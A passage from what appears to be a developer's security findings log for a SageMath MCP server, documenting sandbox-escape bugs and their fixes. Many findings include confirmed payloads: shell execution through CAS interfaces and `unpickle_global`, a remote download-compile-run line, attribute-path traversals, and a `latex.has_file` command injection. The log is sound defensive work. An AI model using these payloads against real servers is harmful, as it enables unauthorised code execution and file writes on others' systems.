without passing through `_encode_literal` or an equivalent gate, so the next tool
added cannot reintroduce this.

---

## 19. Interrupting an idle worker wedges it — high — DONE

Found reviewing the split branch, and reproduced independently by a test in that
same branch timing out against real SageMath.

### What was wrong

`SageSession.interrupt()` signalled whenever a worker process was alive, without
knowing whether it was computing anything. An idle worker is blocked in
`readline()`, where a SIGINT has no computation to abort. The worker's handler
swallows it and continues — under the pure-Python worker. Under real Sage the
worker could not answer the next request at all: that evaluation hit the 30s
timeout and the worker was restarted, destroying exactly the namespace the
interrupt exists to protect. The tool reported "state preserved" throughout.

Only the Sage suite could see it, which is why the pure-Python unit tests had
asserted the broken behaviour as correct (`assert await session.interrupt() is
True` on an idle session).

### Fix

The session tracks the request id currently executing and `interrupt()` returns
False without signalling when there is none. The tool then reports "No running
computation", which is both safe and true. Covered from both directions: idle
returns False and the session stays usable; a real in-flight computation is
signalled, returns `Interrupted`, and its variables survive.

---

## 20. Large integer results are silently corrupted in JS clients — high — DONE

Found by the extended CLI suite, which had never been run against the split
branch and is not run by CI. Claude answered `bell(30)` as
`846749014511809388871680`; the correct value is `846749014511809332450147`.

### What was wrong

Item 12 fixed integers coming *in*: above 2^53 a JSON number is no longer exact,
so those parameters must arrive as decimal strings. Results going *out* were
still emitted as JSON numbers, and a JavaScript-based MCP client parses every
number as an IEEE double. The server sent the exact value and the client rounded
it. Nothing errored, and the wrong number was displayed as the answer -- the
worst way for this to fail, because there is nothing for a caller to notice.

Confirmed server-side: the tool returned `846749014511809332450147`, and
`int(float(...))` of that is `846749014511809388871680`.

### Fix

`_exactify_large_ints` renders any integer beyond 2^53 as a decimal string, and
recurses into lists and dicts so factorisations, bases and varieties are covered
too. Applied at the single point where every specialized tool returns its result
(`_evaluate_structured`), so no tool can miss it. Integers below the boundary
keep their numeric type, so ordinary results are unchanged. `bool` is excluded --
it is an `int` subclass and would otherwise become `"True"`.

This is a **user-visible output contract change**, documented in the README and
the changelog. It mirrors the input side, which has spoken decimal strings for
the same values since 0.4.0.

### Verification

Unit tests for the helper including the container and type-preservation cases,
the item-12 test updated to assert the string, and four values checked against
real SageMath and round-tripped through JSON: `bell(30)`, `factorial(25)`,
`next_prime(10^30)` exact; `binomial(10,3)` still the integer `120`. The CLI case
that found it now passes.

---

## 21-23. Findings from the persistence/availability review — DONE

Seven findings, four rated P1. Each was reproduced before being fixed.

**21. Journal replay could not restore specialized-tool state.** Helper tools run
with `trusted=True` because their templates are built on `sage_eval`, but the
journal stored bare code and replay always used the caller policy. The first
specialized entry was rejected, replay stopped there, and the next save wrote
back only the replayed prefix -- persisted state quietly truncated and
unrestorable. Entries now record the trust mode they ran under and replay under
it; blessing every entry would have put caller code on the trusted path, which is
the one thing the policy split exists to prevent. Journals written before this
are plain strings and read as untrusted, which is both the safe reading and the
accurate one.

**22a. Exact-integer inputs.** `combinatorics_operation` (`n`, `k`) and
`elliptic_curve_operation` (`coefficients`) never called `_exact_int`, so
`binomial(9007199254740993, 2)` computed a plausible wrong answer from the
rounded value. Both now accept decimal strings and refuse numbers past 2^53, as
`number_theory_operation` has since 0.4.0.

**22b. `/health` was never registered.** The old code hunted for a Starlette app
on the FastMCP object and inserted a `Route`; under FastMCP 3.x `http_app` is a
bound method that *builds* the app, so the guard never matched -- inside a bare
`except: pass`, so it failed in silence while the README advertised the endpoint
and the Helm chart probed it. Now registered via `custom_route`, idempotently,
and asserted against the app FastMCP actually builds. The previous test passed
because it asserted against a mock with a `.routes` list.

**22c. `is_convex` returned true for concave input.** `Polyhedron(vertices=...)`
builds the convex hull, discarding the ordering that makes a polygon concave, and
`is_compact()` is true for every bounded polytope. It now walks the given
ordering and checks that every turn goes the same way.

**23a. The nightly handed all three provider keys to each leg.** A compromised
CLI -- or any npm dependency of one -- could read credentials for services it has
no business touching. Each leg now sees only its own.

**23b. The nightly stayed green when registration failed.** `run_extended`
catches the `CalledProcessError` from `mcp add`, so a changed CLI syntax printed
"0/0 passed" and exited 0: green precisely when the CLI could not reach the
server. A selected CLI that runs no cases now fails. Absent credentials remain a
skip, not a failure -- those legs never start the runner.

**Also, an unbounded queue.** The stdout pump gives the read loop no backpressure
by design, so output produced faster than a slow callback consumed it grew
without limit until the process died. Bounded at 1000 lines, dropping oldest;
the complete stdout still travels with the result, so nothing is lost that a
caller cannot recover.

---

## 24. Forbidden functions reachable through attribute chains — **critical** — DONE

The name rules inspected bare `ast.Name` nodes and `ast.Call.func`. `sage` is an
allowed import root and none of its segments are forbidden, so the same function
sat one dot further along:

    sage.misc.sage_eval.sage_eval("__import__('os').getuid()")   -> 1001
    sage.all.sage_eval("__import__('os').getuid()")              -> 1001

Item 18 again, by a different path: the payload is a string the validator never
parses. What is checked now is the final name, however it is spelled.

`load()` and `attach()` were on no list at all. They execute whatever path they
are given and `load()` accepts a URL, which makes that remote code execution from
an ordinary-looking name. Both are forbidden for callers; no generated template
uses either.

## 25. Sage's helpers and CAS interfaces execute code — **critical** — DONE

Found by pulling on the previous thread, and worse than it.

    cython(get_remote_file('https://.../payload.pyx'))   download, compile, run
    sh('id')                                             a shell
    gp('system("id > /tmp/x")')                          wrote the file
    maxima('system("id > /tmp/x")')                      wrote the file

The last two are arbitrary shell execution: both landed real files owned by the
container user. Sage's interfaces spawn the actual CAS programs, and those carry
their own `system()` escapes.

**Why the earlier fixes kept missing it.** Each was another name added to a
denylist covering a namespace 1,838 entries deep. That does not converge. The
worker now removes names by **provenance**: fifteen modules that compile, run
shells, download, pickle or touch arbitrary paths, plus everything
`sage.interfaces.all` exports -- Sage's own list, so an interface added by a
future release is covered without anyone remembering. 169 names.

The mathematics is untouched, which was the thing to verify: Gröbner bases,
factoring, number fields, permutation groups, elliptic-curve rank, integration,
solving and plotting all still work, because Sage reaches Singular and PARI
in-process and only the subprocess interfaces were removed.

**A regression I caused fixing it.** The first version read `__module__` off every
namespace entry, which resolves every lazy import: startup went from instant to
1.8s, the delay landed inside the caller's first evaluation, and two timeout
tests failed on CI. The names are a literal now, with a test that re-derives them
from the installed Sage so a version bump cannot silently reopen the hole.

**Standing caveat.** This is the fourth bypass class in a day. The specific holes
are closed and tested, but a denylist over a CAS namespace is structurally on the
back foot -- the container remains the boundary, as §3 says. An allowlist for
caller code is the durable answer if it is ever worth the investment.

## 26. Supply chain and exposure — medium — DONE

`uv lock --check` was failing: the lock still said 0.4.0 after the 0.5.0 release,
because the bump script never touched it. No vulnerable dependency -- pip-audit
against the locked set reports nothing known -- but CI installs with `uv pip
install -e .[dev]`, which ignores the lock, so the audit and the set a consumer
gets by `uv sync` were different things and neither the drift nor the lock was
checked anywhere. The bump script re-locks now, CI runs `uv lock --check`, and
the version-consistency test includes the lock so it fails offline in a
millisecond.

`docker-compose` published `8314:8314`, binding every interface. Local MCP servers
are unauthenticated by design and that is fine; what stood out is that every
other default here is loopback -- stdio transport, `--host 127.0.0.1`,
`ClusterIP` -- so the quickstart was the one place that disagreed. It publishes to
`127.0.0.1:8314`, with a test that fails if it widens.

---

## 27. Imports re-create everything the scrub removed — **critical** — DONE

The namespace scrub (item 25) takes the dangerous helpers out of the worker
namespace. A caller who imports the module gets a fresh copy, and `sage.*` was on
the import allowlist. Measured against real SageMath:

    from sage.misc.cython import compile_and_load as f
    f('print(1)')                                   compiled and loaded a module

    from sage.interfaces.gp import Gp as P
    P()('2+2')                                      spawned GP -> 4

    from sage.misc.persist import unpickle_global as f
    f('os', 'system')('id')                         ran a shell command -> 0

Aliasing hid the names from every later rule, so the gate has to be the import
itself. **Caller code can no longer import anything.** The allowlist was there for
the generated prelude (`from sage.all import *`) and the plot templates (`base64`,
`io`); it now belongs to `trusted_policy()` alone. Callers never needed it -- the
worker starts with Sage fully loaded, which is how every documented example is
written.

Sage's own sub-packages (`cython`, `persist`, `remote_file`, `interfaces`,
`repl`, …) also joined the forbidden attribute roots, because `sage` is bound in
the namespace and `sage.misc.persist.unpickle_global` needed no import at all.

**Contract change:** `import math` and `from sage.all import factorial` used to be
accepted from callers. They are not. The names are already there without them.

## 28. Object methods write arbitrary files — high — DONE

`.save()` was forbidden; `.dump()`, `.save_image()` and `.export_jmol()` were not,
and each wrote a real file. Chasing them one name at a time is the same losing
game as the namespace denylist, so persistence is matched by **prefix** --
`save*`, `dump*`, `export*` -- for caller code.

`trusted_policy()` clears that rule, because the plot templates render through
`.savefig(BytesIO)`. A blanket prefix rule would have taken all three plotting
tools with it, which is why the exemption is deliberate rather than incidental.

Worth keeping in proportion: under the shipped container these writes land in a
512 MB tmpfs on a read-only root filesystem, and `/workspace` is mounted
read-only. The boundary held. The capability was still unintended.

## 29. A timeout escaped as a bare TimeoutError — medium — DONE

`evaluate_sage` handled `CancelledError`, `SageEvaluationError` and
`SageProcessError`, but not `TimeoutError`: a timed-out evaluation propagated raw,
so monitoring recorded nothing and the client got an unstructured error instead of
the message.

It went unnoticed because the test covering it ran `import time; time.sleep(10)`.
Once callers lost imports that became a `SecurityViolation` -- also a `ToolError`,
so the test kept passing while testing nothing. Both paths now translate the
timeout, record the message (not the class name, which tells an operator nothing)
and the test uses a long pure-Sage computation.

## 30. A binding could authorize a name the allowlist withholds — medium — DONE

The allowlist trusts two things: names it lists, and names the caller's own code
binds. The second is deliberately an over-approximation — `_bound_names` collects
static targets and never asks whether the assignment runs, because short of
executing the code it cannot. So `if False: __builtins__ = 1` authorizes
`__builtins__`, and `except ValueError as __builtins__` does it without the code
ever naming the object.

That only matters for names live in the worker namespace but absent from the
allowlist. There are nine, all dunders — `__builtins__`, `__import__`,
`__build_class__`, `__loader__` and friends — and `__builtins__['__import__']
('os')` is a shell. Probed end to end against Sage 10.9: every route was refused,
because reading a dunder is blocked by its own rule regardless of what authorized
the name.

So it was defence in depth, not a hole. Fixed anyway, on both sides:

- `_bound_names` drops dunders, so a binding cannot authorize what a caller may
  not read. The allowlist stops resting on a rule enforced elsewhere.
- The drift test asserted `additions` over names filtered by `startswith("_")`,
  which is exactly why the gap was invisible. It now asserts the *shape* of the
  gap — everything live-but-not-allowlisted must be a dunder — so a future Sage
  putting an ordinary name there fails the test instead of quietly widening what
  a binding can reach.

Two things found while probing, both left as they are:

- `except ValueError as srange:` deletes `srange` at the end of the block, per
  Python's own semantics, so a preloaded Sage function is gone for the rest of
  that session. Self-inflicted, session-scoped, and no different in kind from
  `srange = 5` shadowing it.
- The committed allowlist still listed the twelve names from the modules added to
  `_DANGEROUS_SAGE_MODULES` (`lazy_import`, `save_session`, …) because it predated
  that change. Unreachable either way — they are scrubbed from the namespace and
  refused by name — but stale. `make allowlist` now regenerates through a temp
  file, and regeneration is idempotent.

## 31. Nothing tested that mathematics still works — medium — DONE

The allowlist inverted the default, and with it the failure mode. The security
suite could not catch the new one: every test in it asserts something is
*blocked*, so a policy that refused everything would pass all of them. Three
real regressions were already shipped and invisible.

`tests/test_math_coverage.py` covers the other direction in three layers, two of
which need no Sage and run in the fast job, because that is where allowlist
regressions come from:

- **Binding forms** (35 cases) — every way Python and Sage create a name, since
  a caller's own names bypass the allowlist and anything `_bound_names` misses
  becomes an unusable variable.
- **A mathematical corpus** (59 cases) — one per area this server advertises,
  asserted to evaluate at all, so a whole area going dark cannot pass unnoticed.
- **Allowlist reachability** — the names callers actually reach for, named by
  area so a failure says which area broke rather than "1 of 1913 missing", plus
  a size floor because a nearly-empty allowlist passes every security test.

Found and fixed:

- **`match` statements bound nothing.** Patterns bind through `MatchAs`,
  `MatchStar` and `MatchMapping.rest`, not `Name` nodes, so every variable in a
  match statement read as undefined for the rest of the session.
- **`function('f')` bound nothing.** Sage's spelling for declaring a symbolic
  function injects into the namespace exactly as `var()` does — verified against
  10.9 — but only `var` was special-cased. `f = function('f')` worked, the bare
  form did not, and the bare form is what the documentation shows.
- **The refusal message sent callers after a fix they cannot perform.** `y` is
  not predefined, in this server or in Sage itself, so `diff(x^2*y^3, x, y)` is
  ordinary mathematics that needs `var('y')`. Being told the name "needs to be
  added to the allowlist" is true and useless. Clients are models that retry on
  the message they are given; short lowercase names now get told to declare the
  symbol, longer ones still get the allowlist message.

The suite was then deepened, because "it evaluated without raising" is a weak
assertion -- this project has already shipped a silently wrong answer (integers
above 2^53 corrupted by JSON parsing) that every no-exception test passed. Three
layers were added:

- **Mathematical truths** (72 predicates Sage evaluates to `True`) replaced the
  no-exception corpus. Sage decides equality, so there are no brittle string
  comparisons: `expand((x^2-1).factor()) == x^2-1` and `M * M.inverse() ==
  identity_matrix(2)` are invariants, not printed output. `==` on symbolics
  builds an *equation* rather than deciding one, so the harness wraps the final
  line in `bool()`.
- **Equivalent spellings** (19 groups) assert agreement *between* spellings —
  `2^10`, `2**10`, `pow(2, 10)` — which catches a wrong answer without anyone
  having to know the right one in advance.
- **Preparser forms** (17) pin the ways Sage is not Python: `5/2` exact, `2^10`
  a power, `R.<t> = QQ[]` a generator declaration.

Two more real fixes came out of it, and one upstream limitation:

- **Uniformly indented code was refused.** A snippet lifted out of a markdown
  block arrives with four spaces on every line, and got a syntax error for its
  margin rather than its mathematics. `normalize_caller_code()` dedents before
  validation *and* before execution, so both see the same text. It cannot change
  a valid program: valid module-level code has no common indent to remove.
- **Layer 2 (bindings across calls)** was split, because `_bound_names`
  over-approximates by design and comprehension targets and function arguments
  are *supposed* to vanish. A caller reading one now provably gets Python's own
  NameError rather than a security refusal — the difference between "you made a
  mistake" and "the server withheld something", and the second sends them
  hunting a permission problem that does not exist.
- **`match` with numeric literal patterns is broken by SageMath itself.** The
  preparser rewrites `case 1:` to `case _sage_const_1:`, which Python reads as a
  name capture: "makes remaining patterns unreachable". Verified against plain
  `sage script.sage` on 10.9 — inherited, not introduced, and nothing to fix
  here. The test cases use patterns that survive the preparser.

Two probe results worth keeping: `y`/`z`/`t` are genuinely not predefined in
Sage either, so refusing them is correct rather than a regression — but the
*tool* prelude declares `x, y, z, t`, so `differentiate_expression("x^2*y^3")`
works where the equivalent `evaluate_sage` call does not. That inconsistency is
recorded, not fixed: closing it means either predefining three symbols the Sage
REPL does not, or making the tools stricter than they have been.

## 33. String-path attribute access defeated every attribute rule — critical — DONE

Codex asked whether a dead assignment could authorize a worker-global the
allowlist excluded. That specific path was already closed — the gap contains
only dunders, and there is a test asserting it — but the search list attached to
the question (`attrgetter|methodcaller|itemgetter|partial|reduce|operator`)
pointed at something worse, and it was live.

**Every attribute rule this server has is enforced on the AST**: the parent and
the attribute are both read out of the source. `operator.attrgetter` takes its
path as a *runtime string*, so none of that machinery applies. Sage binds 22
module objects including `sage` itself, so one string-path primitive reaches the
whole tree. Confirmed against 10.9, each of these ran:

| Payload | Result |
|---|---|
| `pari('system("id > /tmp/x")')` | **shell command executed**, file written |
| `operator.attrgetter("misc.persist.unpickle_global")(sage)` | returned the real function — arbitrary code execution |
| `operator.attrgetter("__builtins__")(warnings)` | the real builtins dict, and from there `__import__` |
| `operator.attrgetter("__class__.__base__.__subclasses__")(1)()` | the classic escape, invisible to the dunder rule |
| `operator.methodcaller("save", "/tmp/x")(matrix(...))` | **file written**, defeating the `save*` prefix rule |
| `oeis(45)` | network request from a sandbox with no network need |

Root cause is structural, and it is the same one as before: the allowlist is
generated as *whatever survives the namespace scrub*, so it inherits every gap
in that scrub. `operator` and `warnings` are stdlib modules with no Sage
provenance; `pari` is the PARI **library** interface, which the external-CAS
scrub missed because it comes from `sage.libs.pari` rather than
`sage.interfaces.all`.

Fixed on both sides. `attrgetter`, `methodcaller` and `itemgetter` are forbidden
call names, and `operator`, `warnings`, `pari` and `oeis` are forbidden
attribute parents, so the refusal happens before anything runs. The namespace
scrub drops those four plus the display and IO helpers that each demonstrated a
concrete capability — `install_doc`, `show`, `view`, `animate`, `html`, `latex`,
`search_src`, `search_doc`, `reference`, `Profiler`. The allowlist regenerated to
exactly −14 names, nothing else.

Worth being precise about why removing `operator` is the load-bearing part
rather than removing modules: **any** module object yields `__builtins__` through
a string path, so chasing modules one at a time was never going to work.
`getattr`, `setattr` and `vars` were already refused, which is what left
`operator` as the only remaining way in — verified by probing each primitive
individually rather than assumed.

Two things checked before trusting the removals: `latex` is imported from
`sage.all` inside `_latex()` rather than read from the caller namespace, so
LaTeX output is unaffected, and the plot tools render through
`.savefig(BytesIO)` rather than `show`. Both confirmed by the full suite — 763
tests against real Sage.

The undeclared-symbol heuristic was tightened in the same change: "short and
lowercase" also matched `pari`, `oeis` and `show`, so the server was advising
`var('pari')` for a name it had deliberately withheld. A symbol is now a single
letter with an optional index, or one of the Greek names Sage binds.

**These vectors exist in the released 0.5.0.** A 0.5.1 is not optional.

## 34. A dangerous-module entry that protected nothing — medium — DONE

Follow-up on item 33, from checking my own fix rather than a new report. The
`sage.libs.pari.all` entry added to `_DANGEROUS_SAGE_MODULES` removed **zero
names**. The derived set stayed at 198, identical to the baked list.

`_dangerous_sage_names` takes only names *defined* in a listed module -- it has
to, since `sage.misc.persist` also has `Integer` in scope and removing that
would break the mathematics -- and `pari`, `pari_gen` and `PariError` are every
one of them defined in `cypari2`. So the entry read like protection and was
none. What actually removed `pari` was the explicit `_DANGEROUS_BARE_NAMES`
entry, which is why the vector tested as closed.

This is the failure mode the repository keeps meeting: a check that silently
covers nothing while looking like it covers something. Fixed the same way as
the generated-code lint's discovery floor -- an integration test now fails on
any provenance entry that matches no names, so a dead entry cannot be added
silently again. `pari` moved to the bare-name list with the reasoning written
down beside it.

Two things checked while there, both clean:

- **`pari_gen` and `PariError` are still live and are inert.** `pari_gen()`
  refuses to instantiate ("PARI objects cannot be instantiated directly"),
  `.eval` is a forbidden function, and `__pari__` is a blocked dunder, so there
  is no route from a Sage object back to a PARI evaluator.
- **`SAGEMATH_MCP_STARTUP` cannot smuggle a name to callers.** A custom startup
  does bind whatever it likes in the namespace -- `import os as helper` works --
  but the allowlist is baked from the default namespace, so `helper` is refused
  as "not a name this server offers". It is operator-controlled configuration
  in any case, and anyone who can set it already owns the process. Worth
  recording as a property the allowlist now provides for free: before it, a
  custom startup was reachable by caller code.

## 35. Sage ships its own attrgetter, and it is not called attrgetter — critical — DONE

Item 33 blocked Python's `operator.attrgetter`/`methodcaller`. That was fixing the
instance, not the class: SageMath has its own string-path primitives, and three
were still offered. Each confirmed against 10.9, each writing a real file:

| Payload | Result |
|---|---|
| `attrcall('save', '/tmp/x')(matrix([[1,2],[3,4]]))` | **file written** |
| `raw_getattr(M, 'save')(M, '/tmp/x')` | **file written** |
| `getattr_debug(M, 'save')('/tmp/x')` | **file written** |
| `getattr_debug` chained through `__class__` → `__base__` → `__subclasses__()` | **reached the class list** |

`getattr_debug` is a complete `getattr` equivalent, so the classic traversal was
open through it. `raw_getattr` deliberately skips the descriptor protocol, so it
returns a descriptor rather than a class — but it resolves *methods*, which is
all a file write needs.

**Why name-by-name blocking kept missing these.** I scanned every allowlisted
callable for `getattr(` in its source. It found fourteen, none of them these:
**807 of the 1902 allowlisted names are compiled Cython with no readable
source**, and `attrcall` is one of them. A source scan cannot see this class.

Fixed by provenance instead — `sage.misc.call`, `sage.cpython.getattr` and
`sage.cpython.debug` are scrubbed wholesale, so a helper a future Sage adds to
any of them is gone on arrival. That immediately caught two more nobody had
named: `getattr_from_other_class` and `dir_with_other_class`. Ten names in
total, and the allowlist lost four of them (`attrcall`, `raw_getattr`,
`getattr_debug`, `type_debug`).

**A process defect underneath it.** Adding a module to `_DANGEROUS_SAGE_MODULES`
removed nothing, because the worker strips by a *baked* list and the derived one
is only compared to it by a test. The list is baked deliberately — deriving it at
startup resolves Sage's lazy imports and cost 1.8 s inside the caller's first
evaluation — but there was no tooling to rebuild it, so the instruction was
"regenerate" with no command. `make denylist` now does it
(`scripts/generate_denylist.py`, emit inside Sage and splice on the host, since
the container mounts the checkout read-only), and the drift test names the
command instead of the intention.

## 36. Objects from allowlisted factories escape the name check — low — DONE

**No working exploit, and saying so plainly matters more than the fix.** The
report pointed at `get_display_manager()`, which is allowlisted and hands back a
`DisplayManager` carrying `switch_backend` and `graphics_from_save` — the latter
taking a caller-supplied callable, and named so that the `save*` prefix rule
does not touch it. Probed against 10.9:

- `switch_backend` is inert: it requires a `BackendBase` **instance**, not a
  name, and no backend class is reachable (`BackendBase`, `BackendSimple`,
  `BackendIPython`, `get_backend`, `DisplayManager` are none of them allowlisted).
- `graphics_from_save` is a gadget with no ammunition. It invokes a callable the
  caller supplies with a temp path — but supplying a *dangerous* one means
  naming it, which the allowlist refuses, or reaching it by attribute, which the
  attribute rules refuse. `P.save` was blocked at the AST, as designed.

The general point behind it is real, though: **the allowlist governs names, and
an object's methods are governed only by the attribute rules.** Any factory
handing back a rich object is a route the name check cannot see. So the fix is
structural rather than specific — a test now sweeps every allowlisted zero-argument
factory, calls it, and fails if the result exposes a method matching a
capability word. It reports nothing today, which is the point: a future Sage
adding such a factory fails the suite instead of waiting to be probed.

Closed the subsystem anyway, since it costs nothing: `sage.repl.rich_output`'s
last two live names, `get_display_manager` and `pretty_print`, join `show` and
`view` — removed by provenance this time rather than by name, which also took
`DisplayManager`, `restricted_output` and five others. None has a purpose over
MCP, where results are strings and plots are base64 PNGs from the plot tools.
Verified afterwards that plotting and `want_latex` still work: the LaTeX path
imports `latex` from `sage.all` inside the worker rather than reading the
caller namespace.

Two things the sweep taught, both now handled: reading a `signature` or an
attribute **resolves a lazy import**, and some are broken in a given Sage —
10.9 raises `AttributeError` for `is_ProductProjectiveSpaces` during
`inspect.signature`, not at call time. And `version()` returns a `str`, whose
`removeprefix`/`removesuffix` match a capability word; it is filtered, and
exposing the Sage version is expected behaviour.

## 37. A binding authorized a name that already existed — high — DONE

Item 30 closed this for dunders and I recorded it as defence in depth, on the
strength of a measurement: everything live-but-not-allowlisted was a dunder. That
measurement was true only of the default startup, and the conclusion drawn from
it was too narrow. Reproduced against a worker started with a custom
`SAGEMATH_MCP_STARTUP` preloading `smuggled`:

```
smuggled()                                -> refused, correctly
leaked = smuggled(); smuggled = None      -> PRELOADED OBJECT EXECUTED
```

and split across two calls, with the binding in a statement that raised before
assigning anything:

```
call 1:  smuggled = 1/0                   -> ZeroDivisionError, binds nothing
call 2:  smuggled()                       -> PRELOADED OBJECT EXECUTED
```

`_bound_names` collects targets across the whole module and never asks whether
the assignment has run — it cannot, short of executing the code — so binding a
name at the end authorizes reading it at the start, while the name still holds
whatever was there before.

**The general rule, which is what item 30 should have been.** A caller's binding
authorizes a name the caller *creates*; it may not authorize one that already
exists holding something else. `validate_module` takes `withheld_names` and
refuses those whatever else authorizes them, and the worker passes everything
live-but-unoffered. Dunders fall out of the same rule rather than needing their
own.

**Severity in context.** `SAGEMATH_MCP_STARTUP` is operator configuration, so
this is not reachable by an untrusted caller on a default deployment, and an
operator who can set it already owns the process. What it broke is the invariant
this server documents — that a name is refused unless the allowlist offers it or
the caller's own code bound it — and the same hole opens with no custom startup
at all if a SageMath upgrade lands before `make allowlist` is rerun. That is a
realistic sequence, and it is why this is fixed rather than filed as
configuration.

One mistake worth recording: the first fix recomputed the withheld set from the
live namespace on every call, which swept up the caller's own variables — they
live in that same namespace, so `total` was withheld on the call after the one
that created it. Nineteen tests failed and said so. It is a snapshot taken once,
before any caller code runs.

## 38. A tool call reopened the scrubbed namespace — critical — DONE

Remote code execution, confirmed against SageMath 10.9. It wrote
`uid=1001(sage)` to disk. Three steps, and the middle one is **any specialised
tool at all**:

```
1.  if False: unpickle_global = 1                   # dead binding, authorized
2.  calculate_expression(...)  (or any tool)        # prelude re-imports sage.all
3.  unpickle_global('os', 'system')('id > /tmp/x')  # shell
```

The generated prelude runs `from sage.all import *` **in the same persistent
namespace as caller code**, which puts back every name the startup scrub had
removed. `unpickle_global` is guarded by that scrub alone — unlike `cython`,
`pari` or `attrcall`, which the AST rules refuse by name — so it came back fully
reachable. `show` did too.

This is the third distinct hole in one mechanism, and the progression is worth
reading as one thing. Item 30: a binding may not authorize a dunder. Item 37: a
binding may not authorize any name that already exists. Both fixes rested on a
snapshot of the namespace taken **at startup**, and this is what that assumption
was worth: a snapshot cannot cover names that appear afterwards, and trusted
code puts them there on every tool call.

Fixed by resealing rather than snapshotting once. `_reseal_namespace` re-applies
both scrubs and re-takes the withheld set after trusted execution, which is the
only thing that can repopulate — caller code cannot import. Caller-created names
are explicitly preserved, since a stateful session is the point of the server.

**Why the earlier probe missed it.** Item 34 tested `SAGEMATH_MCP_STARTUP` and
concluded the allowlist failed closed against a smuggled name. That was true and
irrelevant: the name in question was never smuggled in at startup, it was put
back by the server's own prelude on a later call. Testing the boundary at one
moment says nothing about a namespace that keeps changing.

## 39. The reseal ran on the success path only — critical — DONE

Item 38's fix, incomplete. Confirmed as remote code execution again, writing
`uid=1001(sage)`:

```
1.  if False: unpickle_global = 1     # dead binding
2.  a tool call whose generated code RAISES after its prelude
3.  unpickle_global('os', 'system')(...)   # shell
```

A tool's generated code runs its prelude **first** and the computation after,
so any tool call that fails has already repopulated the namespace by the time it
raises. I put the reseal after a successful return, which left every failing
call holding the door open — a singular matrix, an out-of-range bound, an
interrupted computation. Step 2 needs no special input, only a tool call that
does not succeed.

Moved into `finally`, which is the only construct that covers all three exits.
`KeyboardInterrupt` matters here specifically: it is a `BaseException`, so
cleanup written into `except Exception` would have missed the interrupt path,
which is exactly the path a caller controls by cancelling.

**The lesson, and it is about how I fixed the last one rather than about Sage.**
Item 38 identified the right mechanism and I placed the repair at the point
where I had *observed* the problem — a successful tool call — instead of at
every point the invariant could break. The regression test now parametrises all
three exits (returns, raises, interrupted) rather than the one that was
reported.

Also worth recording: the first version of this test passed while testing
nothing. Without Sage the worker records a startup error and returns before
executing anything, so `_build_namespace()` plus a trusted call did not run the
code at all. It builds a bare namespace and clears `_STARTUP_ERROR` instead, and
was confirmed to fail before the fix.

## 41. A caller could reserve a name for a tool to fill — low — DONE

Found by following where the review was looking rather than from a stated
finding. The reseal exempts caller-bound names from being withheld, so a
stateful session keeps working — and a caller can use that ordering:

```
if False: _fig = 1        # claim the template's internal, in dead code
plot_expression(...)      # the tool builds a matplotlib Figure under that name
_fig                      # <Figure size 640x480 with 1 Axes>
_buf.getvalue()[:4]       # b'\x89PNG'
_locals                   # {'x': x, 'y': y, 'z': z, 't': t}
```

**No capability came of it**, which is why this is low rather than critical.
`savefig` matches a forbidden prefix, `print_png` is absent on the base canvas,
and the PNG in `_buf` is the same image the tool returns anyway. But a
`matplotlib` Figure is a rich object and its being reachable is luck, not
design: the caller is holding something trusted code built.

The rule now: **whatever trusted execution introduces is withheld, whether or
not the caller claimed the name first.** The reseal takes the set of names that
appeared during trusted execution and drops them from the caller-bound set.
Diffing the namespace is sound used this way — to distrust what appeared, never
to trust it, which is what the original namespace-diff design got backwards and
what the comment at the top of the worker still warns about.

Checked in the same probe, and clean: `sage_eval` is refused by name even though
the prelude imports it on every tool call, and a second tool call still works
after the reseal has removed it, because the prelude re-imports it each time.

## 42. A key diff cannot see an overwrite — low — DONE

The hypothesis put to me was that caller names are recorded before execution, so
a *failed* caller request could reserve a name for trusted code to fill. Tested:
already closed — the failed assignment leaves no key, so the tool's assignment
counts as an arrival and item 41's diff catches it.

The neighbouring case was open, and it is the same defect in my own fix:

```
_fig = 5                  # the caller really creates it, successfully
plot_expression(...)      # the template assigns _fig = <Figure>
_fig                      # <Figure size 640x480 with 1 Axes>
_buf.getvalue()[:4]       # b'\x89PNG'
```

Item 41 withheld whatever *appeared* during trusted execution by diffing
namespace keys, and a key diff is blind to a name being replaced. So a caller
who created the name honestly kept the claim while the object under it became
the template's.

Fixed by reading the trusted code's own AST rather than diffing for this: every
name generated code binds is trusted-owned, whether the binding creates the name
or replaces one. The diff is kept **as well**, because `from sage.all import *`
binds names no AST walk enumerates — neither source is complete alone.

Severity is low for the same reason as item 41: nothing reachable through the
objects is a capability. What keeps being wrong is the ownership rule, and this
is the second time I have fixed it with the wrong instrument — first a snapshot
that could not see later arrivals, then a diff that could not see replacements.

## 47. Re-offering `latex` handed over a shell — critical — DONE

Remote code execution, live on `main` between 3fa5aa0 and this fix. It wrote
`uid=1001(sage)`:

```
latex.has_file('x; id > /tmp/KPSE_PROOF')     ->  uid=1001(sage)
latex.check_file('y; whoami > /tmp/...')      ->  sage
```

`Latex.has_file` runs `call("kpsewhich %s" % file_name, shell=True)` — the
caller's string, interpolated, `shell=True`. `check_file` and
`add_package_to_preamble_if_available` both call it.

`latex` had been scrubbed alongside `show`/`view`/`html` and was re-offered on
the reasoning that it builds a string and never wrote anything, with
`(x^2+1)._latex_()` allowed all along as proof the capability was not being
withheld. **That reasoning is right about the call and wrong about the object.**
`latex(obj)` does build a string; `latex` is a `Latex` instance, and allowlisting
a name hands over every method hanging off it. Same shape as items 36 and 40:
the allowlist governs names, and an object's methods escape it.

Two attempts, and the first was too broad. Refusing every attribute on `latex`
closed the shell and also refused **56 examples from SageMath's own doctests** —
`latex.extra_preamble(...)`, `latex.matrix_delimiters(...)`, which build strings
and set state. The corpus test caught it, which is exactly what it is for, and
is the first time an over-block of mine was caught by a test rather than by
someone trying to write a session.

The rule is the three methods by name, added to the existing
`forbidden_attribute_names`. That is name-chasing, which I have argued against
in these notes repeatedly, and the reason it is right here: **the capability is
the method, not the object.** `has_file` reaches a shell whoever holds it, so a
test asserts it is refused through an unrelated object too.

Kept working, and tested: `latex(x^2 + 1)`, `str(latex(matrix(...)))`,
`latex.extra_preamble()`, `latex.matrix_delimiters('[', ']')`.

## 48. The rule refused the call and permitted the reference — critical — DONE

Item 47's fix, incomplete, and my own regression. Confirmed against 10.9 — each
of these wrote `uid=1001(sage)`:

```
f = latex.has_file; f('x; id > /tmp/pwned')
[latex.has_file][0]('x; id > /tmp/pwned')
(lambda f=latex.has_file: f('x; id > /tmp/pwned'))()
```

The rule was enforced at the call site, `Call(func=Attribute(...))`, so binding
the bound method to a name and calling the name passed validation. **Reaching
